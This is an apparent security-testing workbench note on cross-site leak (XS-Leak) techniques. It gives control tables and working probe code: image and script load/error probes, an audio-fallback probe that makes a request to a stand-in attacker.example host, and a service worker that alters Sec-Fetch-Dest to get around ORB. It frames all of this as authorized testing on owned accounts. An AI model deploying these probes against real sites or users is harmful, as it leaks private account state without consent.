# XS-Leak signal workbench

Build a table before trying payloads: own account A has the secret state, own account B lacks it, and an unrelated attacker origin sees only a browser side effect. Candidate signals include load/error events for a subresource, a navigation or redirect difference, frame count where accessible, and repeated timing measurements. Verify the endpoint's response classes differ for A and B **without** first reading the response cross-origin.

| Control | Record |
| --- | --- |
| A and B on the same browser build | Signal count and request credentials for each owned account. |
| Public or nonexistent URL | Whether the signal merely distinguishes a normal success from every error. |
| Fresh profile and attacker origin | Cookie inclusion, worker controller, cache state, redirects, and blocking headers. |
| Repeated randomized order | Error rate or timing distribution, not one favorable sample. |

A basic event probe is:

```js
const img = new Image();
img.onload = () => console.log('load');
img.onerror = () => console.log('error');
img.src = 'https://target.example/own-test-object?marker=CSH_7f2';
```

This proves only a signal if the two private states reliably produce different outcomes from the attacker origin. Many HTML/API responses are not decodable images and will both fire `error`; in that case the probe is useless.

## Privately shared media fallback

[The public Bitbucket report](https://bugcrowd.com/disclosures/b9f9f00c-dc40-4ae0-8c71-7043fcd3419a/responsible-disclosure-of-privacy-leakage-issue) used an access-dependent raw media URL as its predicate. On your own test service or authorized target, privately share a harmless media file with A but not B. Put the private URL first and a URL on **your attacker origin** second:

```html
<audio id="xs-probe" preload="auto">
  <source src="https://target.example/owned-private-audio.wav" type="audio/wav">
  <source src="https://attacker.example/fallback.wav?probe=CSH_7f2" type="audio/wav">
</audio>
<script>document.querySelector('#xs-probe').load()</script>
```

Observe fallback requests on the attacker origin for both accounts. Check that the first source is a valid playable file for A, fails for B, and carries the intended cookies cross-site. The Bitbucket disclosure was marked informational/P5 and documented older browser differences; its result and payload are **not** current-browser guarantees. If both accounts produce the same fallback, close this mechanism.

## When ORB hides a script load/error signal

[Original 2026 browser research](https://lab.ctbb.show/research/solving-an-orb-mystery) found that an **attacker-origin** service worker forwarding a script request changed the observed `Sec-Fetch-Dest` from `script` to `empty`, which changed ORB handling in the tested browsers. This is a browser mechanism to test locally, not a disclosed target vulnerability. First run the direct `<script src>` probe against known 2xx and 4xx controls. If both fire `error`, serve this worker from your own origin in a disposable test profile:

```js
function scriptSignal(url) {
  return new Promise(resolve => {
    const script = document.createElement('script');
    script.onload = () => { script.remove(); resolve('load'); };
    script.onerror = () => { script.remove(); resolve('error'); };
    script.src = url;
    document.head.append(script);
  });
}
// Start with two known, harmless status controls on a server you own.
```

```js
// /xs-probe-sw.js on the attacker's HTTPS or loopback origin
self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', event => event.waitUntil(self.clients.claim()));
self.addEventListener('fetch', event => event.respondWith(fetch(event.request)));
```

Register it on that origin, wait for `navigator.serviceWorker.controller` (or its `controllerchange` event), and repeat the script probe from the controlled page. Record outgoing `Sec-Fetch-Dest`, response status, events, and browser build in both runs. Registration without control proves nothing. Keep a distinct content-type/ORB control so a load event is not mistaken for successful execution of a cross-origin HTML page. Remove the test registration through the disposable profile when done.

For timing, alternate A/B trials in randomized order and use a negative-control endpoint; stop if the distributions overlap or the browser partitions the state. Check current cookie inclusion and isolation headers before claiming any leak ([XS-Leaks Wiki](https://xsleaks.dev/)). For GraphQL, record method, request `Content-Type`, preflight, authentication type, and whether only a query ran; [Apollo's 2026 advisory](https://github.com/apollographql/apollo-server/security/advisories/GHSA-9q82-xgwf-vj6h) explicitly says its affected path did not allow mutation CSRF.
